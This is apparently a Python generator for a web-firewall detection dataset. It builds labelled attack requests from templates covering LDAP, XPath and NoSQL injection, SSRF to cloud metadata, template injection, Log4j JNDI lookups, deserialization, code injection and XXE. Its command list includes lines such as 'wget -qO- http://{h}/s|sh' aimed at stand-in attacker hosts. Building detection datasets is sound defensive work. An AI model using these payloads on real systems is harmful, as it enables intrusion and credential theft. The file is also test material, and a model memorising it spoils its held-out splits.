"""First-party grammar for attack families that public corpora barely cover (`wafi_rare_families`).

Every template is one attack idea; its slots only vary names, commands and values. `group_id` is the template, so the
templates in `train` never appear in `val` or `locked_holdout`: scores there measure new ideas, not new slot values.
"""

from __future__ import annotations

import base64
import json
import random
import re
import urllib.parse
from typing import Any, Callable, Dict, List, Tuple

from wafi_datasets.core.http_wrap import browser_headers
from wafi_datasets.generators import register_generator
from wafi_datasets.generators.base import SuiteGenerator

_CMDS = ("id", "whoami", "cat /etc/passwd", "uname -a", "curl http://{h}/x", "wget -qO- http://{h}/s|sh", "nslookup {h}",
         "sleep 7", "ping -c 3 {h}", "ls -la /tmp", "touch /tmp/pwn", "ipconfig /all", "powershell -enc SQBFAFgA")
_HOSTS = ("oob.example.net", "cb.attacker.test", "192.0.2.44", "198.51.100.7:8000", "x7f3.dns.example.org")
_ATTRS = ("uid", "cn", "mail", "sAMAccountName", "userPassword", "memberOf", "objectClass", "description", "title", "ou")
_NAMES = ("admin", "root", "guest", "alice", "test", "svc_backup", "j.doe", "administrator", "operator")
_NODES = ("user", "users/user", "employee", "account", "book", "product", "accounts/account", "item")
_FIELDS = ("password", "username", "email", "role", "token", "isAdmin", "status", "price", "name", "resetToken")

_TEMPLATES: Dict[str, Tuple[str, ...]] = {
    "ldap": (
        "*)({a}=*", "{n})(|({a}=*", "*)({a}=*))(|({a}=*", "{n})({a}=*))%00", "*)(|({a}={n}*)", "{n}*)((|{a}=*)",
        "*))(|(objectClass=*", "{n})(!(&({a}=0", "*()|&'", "{n})(&)", "*)({a}>=1", "(&({a}={n})({b}=*))",
        "{n})({a}:caseExactMatch:=*", "*)(userAccountControl:1.2.840.113556.1.4.803:=2", "\\2a\\29\\28{a}=\\2a",
        "{n}\\29\\28|\\28{a}=\\2a", "*)(&({a}={n})(!({b}=x", ")({a}=*))(&({b}={n}",
    ),
    "xpath": (
        "' or '1'='1' or ''='", "{n}' or 1=1 or 'a'='b", "' or count(//{d})>{i} or 'x'='y", "x' or name()='{f}' or 'x'='y",
        "'] | //{d}/{f} | //x['", "' and string-length(//{d}[{i}]/{f})={i} and '1'='1", "1 or count(parent::*[position()={i}])=0",
        "' or substring(//{d}[{i}]/{f},1,1)='a' or ''='", "\"] | //* | //x[\"", "' or contains({f},'{n}') or '1'='2",
        "{n}' and count(/*)=1 and '1'='1", "')] | //{d}[1]/{f}/text() | //a[('", "' or position()={i} or ''='",
        "doc(concat('http://{h}/',encode-for-uri(//{d}[1]/{f})))", "' or starts-with(//{d}/{f},'{n}') or '", "..//{d}/{f}",
        "' or local-name(/*[1])='{f}' or '1'='2", "{i} or //{d}/{f}/text()='{n}'",
    ),
    "nosqli": (
        "[$ne]={n}", "[$gt]=", "[$regex]=^{n}.*", "[$in][]={n}", "[$exists]=true", "[$nin][]={n}", "[$where]=sleep({i}000)",
        "' || this.{f} == '{n}' || '1'=='2", "';sleep({i}000);var x='", "' && this.{f}.match(/^{n}/) && '1'=='1",
        "{n}'; return true; var a='", "' || '1'=='1' //", "'; db.{f}.drop(); //", "true, $where: '1 == 1'",
        ", $or: [ {{}}, {{'a':'a", "' } ], $comment:'successful MongoDB injection'", "1; return this.{f} != null",
        "{n}', $or: [ {{}}, {{ '{f}':'", "function(){{return this.{f}=='{n}'}}", "'||(function(){{var d=new Date();while(new Date()-d<{i}000);}})()||'",
    ),
    "ssrf": (
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://169.254.169.254/latest/user-data",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01", "gopher://127.0.0.1:6379/_FLUSHALL",
        "dict://127.0.0.1:{p}/info", "http://127.0.0.1:{p}/admin", "http://[::1]:{p}/server-status", "http://2130706433:{p}/",
        "http://0x7f000001/manager/html", "http://0177.0.0.1:{p}/", "http://127.1:{p}/actuator/env", "http://localhost.{h}/@127.0.0.1",
        "http://{h}@169.254.169.254/latest/", "http://100.100.100.200/latest/meta-data/", "file:///etc/{f}",
        "http://169.254.170.2/v2/credentials/", "http://[::ffff:a9fe:a9fe]/latest/meta-data/", "ftp://{h}:{p}/%0d%0aSTOR",
        "http://169.254.169.254.nip.io/latest/meta-data/", "http://127.0.0.1:2375/containers/json", "http://localhost:9200/_cat/indices",
    ),
    "ssti": (
        "{{{{{x}*{y}}}}}", "${{{x}*{y}}}", "#{{{x}*{y}}}", "<%= {x}*{y} %>", "{{{{config.items()}}}}", "{{{{''.__class__.__mro__[1].__subclasses__()}}}}",
        "{{{{request.application.__globals__.__builtins__.__import__('os').popen('{c}').read()}}}}",
        "{{{{cycler.__init__.__globals__.os.popen('{c}').read()}}}}", "{{{{lipsum.__globals__['os'].popen('{c}').read()}}}}",
        "{{{{_self.env.registerUndefinedFilterCallback('system')}}}}{{{{_self.env.getFilter('{c}')}}}}", "{{{{['{c}']|filter('system')}}}}",
        "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${{ex(\"{c}\")}}", "#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))$rt.getRuntime().exec('{c}')",
        "<%= `{c}` %>", "<%= system('{c}') %>", "{{php}}system('{c}');{{/php}}", "{{system('{c}')}}", "${{T(java.lang.Runtime).getRuntime().exec('{c}')}}",
        "*{{T(java.lang.Runtime).getRuntime().exec('{c}')}}", "__${{new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('{c}').getInputStream()).next()}}__::.x",
        "#{{root.process.mainModule.require('child_process').execSync('{c}')}}", "{{{{#with \"s\" as |string|}}}}{{{{this.push (lookup string.sub \"constructor\")}}}}{{{{/with}}}}",
        "{{{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('{c}')\")()}}}}", "@({x}*{y})", "@(System.Diagnostics.Process.Start(\"{c}\"))",
    ),
    "jndi": (
        "{log4j}", "%{{(#a=@java.lang.Runtime@getRuntime().exec('{c}'))}}", "${{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(@java.lang.Runtime@getRuntime().exec('{c}'))}}",
        "%{{{x}*{y}}}", "${{@java.lang.Runtime@getRuntime().exec('{c}')}}", "#{{T(java.lang.System).getenv()}}", "${{script:javascript:java.lang.Runtime.getRuntime().exec('{c}')}}",
        "${{url:UTF-8:http://{h}/}}", "${{dns:address|{h}}}", "%24%7B%28%23rt%3D%40java.lang.Runtime%40getRuntime%28%29%29.exec%28%27{c}%27%29%7D",
        "T(org.springframework.util.StreamUtils).copy(T(java.lang.Runtime).getRuntime().exec(\"{c}\").getInputStream(),null)", "ldap://{h}:1389/Basic/Command/Base64/aWQ=",
        "{{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://{h}:1389/x\",\"autoCommit\":true}}", "${{\"\".getClass().forName(\"java.lang.Runtime\").getMethod(\"exec\",\"\".getClass())}}",
        "${{sys:user.name}}${{jndi:rmi://{h}:1099/{n}}}", "%{{#context['xwork.MethodAccessor.denyMethodExecution']=false}}",
    ),
    "deserialization": (
        "O:8:\"stdClass\":1:{{s:4:\"{f4}\";s:{ln}:\"{n}\";}}", "a:1:{{i:0;O:{ln}:\"{n}\":0:{{}}}}", "O:21:\"JDatabaseDriverMysqli\":3:{{s:2:\"fc\";O:17:\"JSimplepieFactory\":0:{{}}}}",
        "{java}", "{pickle}", "{dotnet}", "__proto__[{f}]={n}", "{{\"__proto__\":{{\"{f}\":true}}}}", "{{\"constructor\":{{\"prototype\":{{\"{f}\":\"{n}\"}}}}}}",
        "{{\"rce\":\"_$$ND_FUNC$$_function(){{require('child_process').exec('{c}')}}()\"}}", "--- !ruby/object:Gem::Installer\ni: x", "!!python/object/apply:os.system ['{c}']",
        "!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL [\"http://{h}/\"]]]]", "<java class=\"java.beans.XMLDecoder\"><object class=\"java.lang.ProcessBuilder\"><string>{c}</string></object></java>",
        "{{\"$type\":\"System.Windows.Data.ObjectDataProvider, PresentationFramework\",\"MethodName\":\"Start\"}}", "O:1:\"A\":1:{{s:3:\"cmd\";s:{cl}:\"{c}\";}}",
        "{{\"@type\":\"org.apache.ibatis.datasource.jndi.JndiDataSourceFactory\",\"properties\":{{\"data_source\":\"rmi://{h}/x\"}}}}", "[\"ch.qos.logback.core.db.DriverManagerConnectionSource\",{{\"url\":\"jdbc:h2:mem:\"}}]",
    ),
    "code_injection": (
        "<?php system($_GET['{f}']); ?>", "<?=`{c}`?>", "${{@eval($_POST[{f}])}}", "{{${{phpinfo()}}}}", ";phpinfo();", "';system('{c}');//", "\".system('{c}').\"",
        "eval(compile('import os;os.system(\"{c}\")','x','exec'))", "__import__('os').system('{c}')", "require('child_process').execSync('{c}').toString()",
        "global.process.mainModule.constructor._load('child_process').exec('{c}')", "assert(base64_decode('{b64}'))", "call_user_func('system','{c}')", "{n}');eval(\"{f}\");//",
        "Runtime.getRuntime().exec(\"{c}\")", "new ProcessBuilder(new String[]{{\"sh\",\"-c\",\"{c}\"}}).start()", "exec(\"{c}\")#", "data://text/plain;base64,{b64}", "preg_replace('/.*/e','system(\"{c}\")','')",
        "`{c}`.to_s", "Function('return process')().mainModule.require('fs').readFileSync('/etc/passwd')", "this.constructor.constructor('return process.env')()",
    ),
    "xxe": (
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY {n2} SYSTEM \"file:///etc/passwd\">]><r>&{n2};</r>", "<!DOCTYPE foo [<!ENTITY % {n2} SYSTEM \"http://{h}/e.dtd\"> %{n2};]><foo/>",
        "<!DOCTYPE d [<!ENTITY {n2} SYSTEM \"php://filter/convert.base64-encode/resource=index.php\">]><d>&{n2};</d>", "<foo xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include parse=\"text\" href=\"file:///etc/{f}\"/></foo>",
        "<!DOCTYPE l [<!ENTITY a \"lol\"><!ENTITY b \"&a;&a;&a;&a;\"><!ENTITY c \"&b;&b;&b;\">]><l>&c;</l>", "<svg xmlns=\"http://www.w3.org/2000/svg\"><image href=\"expect://{c}\"/></svg>",
        "<?xml version=\"1.0\"?><!DOCTYPE x PUBLIC \"-//{n}//EN\" \"http://{h}/x.dtd\"><x/>", "<!DOCTYPE r [<!ELEMENT r ANY><!ENTITY {n2} SYSTEM \"http://169.254.169.254/latest/meta-data/\">]><r>&{n2};</r>",
        "<soap:Body><foo><![CDATA[<!DOCTYPE doc [<!ENTITY % d SYSTEM \"http://{h}/\"> %d;]><x/>]]></foo></soap:Body>", "<?xml-stylesheet type=\"text/xsl\" href=\"http://{h}/x.xsl\"?><r/>",
        "<!DOCTYPE r [<!ENTITY {n2} SYSTEM \"jar:http://{h}/a.zip!/b\">]><r>&{n2};</r>", "<!DOCTYPE m [<!ENTITY % f SYSTEM \"file:///etc/hostname\"><!ENTITY % e \"<!ENTITY &#x25; s SYSTEM 'http://{h}/?%f;'>\">%e;%s;]><m/>",
    ),
}
_RAW_KEY = {"nosqli"}  # `field[$ne]=x`: the operator is part of the parameter name


def _log4j(rng: random.Random, host: str) -> str:
    """`${jndi:ldap://..}` with a random subset of its letters hidden inside nested lookups."""
    hide: Tuple[Callable[[str], str], ...] = (
        lambda c: c, lambda c: c, lambda c: f"${{::-{c}}}", lambda c: f"${{lower:{c.upper()}}}", lambda c: f"${{upper:{c}}}",
        lambda c: f"${{env:{rng.choice('ABXQ')}{rng.randint(1, 99)}:-{c}}}", lambda c: f"${{sys:{rng.choice('xyz')}:-{c}}}",
    )
    word = "".join(rng.choice(hide)(c) for c in "jndi")
    proto = "".join(rng.choice(hide)(c) for c in rng.choice(("ldap", "rmi", "dns", "ldaps")))
    return f"${{{word}:{proto}://{host}/{rng.choice(('a', '${hostName}', '${env:USER}', 'x/y', '${java:version}'))}}}"


def _serialized(kind: str, rng: random.Random, cmd: str) -> str:
    if kind == "java":
        classes = ("java.util.PriorityQueue", "org.apache.commons.collections.functors.InvokerTransformer", "java.util.HashMap", "sun.reflect.annotation.AnnotationInvocationHandler")
        name = rng.choice(classes).encode()
        raw = b"\xac\xed\x00\x05sr\x00" + bytes([len(name)]) + name + rng.randbytes(24) + cmd.encode()
    elif kind == "pickle":
        raw = b"\x80\x04cposix\nsystem\n(V" + cmd.encode() + b"\ntR."
    else:
        raw = b"\x00\x01\x00\x00\x00\xff\xff\xff\xff\x01" + b"System.Collections.Generic.SortedSet`1" + rng.randbytes(16) + cmd.encode()
    return base64.b64encode(raw).decode()


# `{slot}` is replaced, `{{` and `}}` are literal braces, any other single brace stays as written.
_TOKEN = re.compile(r"\{\{|\}\}|\{(\w+)\}")


def render(template: str, rng: random.Random) -> str:
    host = rng.choice(_HOSTS)
    cmd = rng.choice(_CMDS).format(h=host)
    name = rng.choice(_NAMES)
    for kind in ("java", "pickle", "dotnet"):
        if template == f"{{{kind}}}":
            return _serialized(kind, rng, cmd)
    slots = dict(
        a=rng.choice(_ATTRS), b=rng.choice(_ATTRS), n=name, n2=rng.choice(("xxe", "ent", "file", "p1", "ext")), d=rng.choice(_NODES),
        f=rng.choice(_FIELDS), f4=rng.choice(("name", "role", "data", "file")), i=rng.randint(1, 9), p=rng.choice((80, 8080, 6379, 9200, 5000, 22, 3306)),
        h=host, x=rng.randint(2, 99999), y=rng.randint(2, 99999), c=cmd, cl=len(cmd), ln=len(name),
        b64=base64.b64encode(f"system('{cmd}');".encode()).decode(), log4j=_log4j(rng, host),
    )
    return _TOKEN.sub(lambda m: str(slots[m[1]]) if m[1] in slots else m[0][: max(1, len(m[0]) // 2)] if not m[1] else m[0], template)


@register_generator("wafi_rare_families")
class WafiRareFamiliesGenerator(SuiteGenerator):
    description = "Template-grouped grammar for LDAP, XPath, NoSQL, SSRF, SSTI, lookup, deserialization, code and XXE."

    variants_per_template = 24

    def generate_records(self) -> List[Dict[str, Any]]:
        out: List[Dict[str, Any]] = []
        for family, templates in _TEMPLATES.items():
            for t_idx, template in enumerate(templates):
                rng = random.Random(f"{family}:{template}")
                seen: set[str] = set()
                for _ in range(self.variants_per_template * (8 if template == "{log4j}" else 1)):
                    value = render(template, rng)
                    if value not in seen:
                        seen.add(value)
                        out.append(self._case(family, t_idx, len(seen), value, rng))
        return out

    @staticmethod
    def _case(family: str, t_idx: int, n: int, value: str, rng: random.Random) -> Dict[str, Any]:
        field = rng.choice(("q", "name", "user", "data", "id", "filter", "input", "value", "url", "template"))
        headers = browser_headers("portal.example.com", rng)
        method, uri, body = "GET", "/api/items", ""
        if value.startswith("<") and family == "xxe":
            method, body, headers["Content-Type"] = "POST", value, "application/xml"
        elif family in _RAW_KEY and value.startswith("[$"):
            uri = f"/api/items?{field}{value}"
        elif rng.random() < 0.4:
            uri = f"/api/items?{field}={urllib.parse.quote(value, safe='' if rng.random() < 0.7 else chr(39) + '()*')}"
        elif rng.random() < 0.5:
            method, headers["Content-Type"] = "POST", "application/x-www-form-urlencoded"
            body = urllib.parse.urlencode({field: value})
        else:
            method, body, headers["Content-Type"] = "POST", json.dumps({field: value}), "application/json"
        return {
            "case_id": f"{family}_{t_idx}_{n}", "label": "attack", "bucket": "injection_attack", "attack_class": family,
            "orig_class": family, "group_id": f"{family}:{t_idx}", "method": method, "uri": uri,
            "headers": [[k, v] for k, v in headers.items()], "body": body, "meta": {"attack_value": value},
        }
